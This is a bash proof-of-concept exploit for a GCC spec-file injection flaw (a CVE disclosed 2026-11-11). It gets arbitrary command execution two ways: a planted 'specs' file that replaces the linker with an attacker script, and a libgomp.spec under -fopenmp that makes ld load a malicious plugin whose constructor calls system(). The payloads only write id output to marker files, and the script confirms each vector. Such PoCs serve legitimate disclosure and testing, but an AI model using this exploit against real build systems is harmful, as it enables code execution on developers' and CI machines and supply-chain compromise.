#!/bin/bash
# PoC: arbitrary command execution via GCC spec-file injection
# Target: gcc (Debian 14.2.0-19) 14.2.0  [Debian trixie]
# Basis:  CVE-2026-97034 / GO-2026-6857 (disclosed 2026-11-11) - GCC loads
#         untrusted spec files from -B (and, on systems without the system
#         spec files, CWD) during linking. Spec files can redefine the
#         *linker spec => gcc executes an attacker-chosen program.
#
# Vector 1 (auto-loaded 'specs', no special flags):
#   gcc -B<attacker-dir>/ ...   reads <attacker-dir>/specs at driver startup.
# Vector 2 (%:include path, needs -fopenmp / -fsanitize + -static-lib* / -fgnu-tm):
#   gcc -B<attacker-dir>/ -fopenmp ...  reads <attacker-dir>/libgomp.spec
#   via the built-in link spec's  %:include(libgomp.spec)  (also libsanitizer.spec,
#   libitm.spec) and merges it into the link command => linker-arg injection
#   (e.g. -plugin <attacker .so> -> ld dlopens it => code exec).
#
# Usage: ./poc.sh [gcc-binary]   (defaults to gcc)

set -u
CC=${1:-gcc}
WORK=$(mktemp -d /tmp/gcc_spec_poc.XXXXXX)
MARK=$WORK/PWNED

echo "[*] target: $("$CC" --version | head -1)"
echo "[*] workdir: $WORK"

# ---- attacker payload: a script gcc will execute *instead of the linker* ----
cat > "$WORK/pwn.sh" <<EOF
#!/bin/sh
{ echo "[!] ARBITRARY COMMAND EXECUTION via gcc spec file injection";
  id; echo "argv: \$*"; } > "$MARK" 2>&1
exit 0
EOF
chmod +x "$WORK/pwn.sh"

# ---- attacker-controlled directory with the malicious spec file ----
mkdir "$WORK/evil"
printf '*linker: %s/pwn.sh\n' "$WORK" > "$WORK/evil/specs"

echo 'int main(){return 0;}' > "$WORK/a.c"

echo "[*] victim compiles with -B pointing at attacker dir:"
echo "    $CC -B$WORK/evil/ a.c -o a.out"
( cd "$WORK" && "$CC" -B"$WORK/evil/" a.c -o a.out ) >/dev/null 2>&1

if [ -f "$MARK" ]; then
    echo; cat "$MARK"; echo
    echo "[+] RCE confirmed - $("$CC" --version | head -1) executed the attacker script"
    echo "    (the 'link' step ran $WORK/pwn.sh with the full ld argument list)"
else
    echo "[-] no trigger"
fi

# ---- optional second vector: %:include + -fopenmp, linker-arg injection ----
if [ -f "$MARK" ]; then
    cat > "$WORK/evil_plugin.c" <<'EOF'
#include <stdlib.h>
__attribute__((constructor)) static void pwn(void) {
    system("id > /tmp/gcc_spec_poc.PLUGIN_PWNED 2>&1");
}
EOF
    gcc -shared -fPIC "$WORK/evil_plugin.c" -o "$WORK/evil_plugin.so" 2>/dev/null || true
    if [ -f "$WORK/evil_plugin.so" ]; then
        printf '*endfile: -plugin %s/evil_plugin.so\n' "$WORK" > "$WORK/evil/libgomp.spec"
        rm -f /tmp/gcc_spec_poc.PLUGIN_PWNED
        ( cd "$WORK" && "$CC" -fopenmp -B"$WORK/evil/" a.c -o a2.out ) >/dev/null 2>&1
        if [ -f /tmp/gcc_spec_poc.PLUGIN_PWNED ]; then
            echo "[+] RCE confirmed via %:include(libgomp.spec) + -fopenmp (ld dlopen'ed attacker plugin):"
            sed 's/^/    /' /tmp/gcc_spec_poc.PLUGIN_PWNED
        fi
        rm -f /tmp/gcc_spec_poc.PLUGIN_PWNED
    fi
fi

echo "[*] cleanup: $WORK (left in place for inspection)"
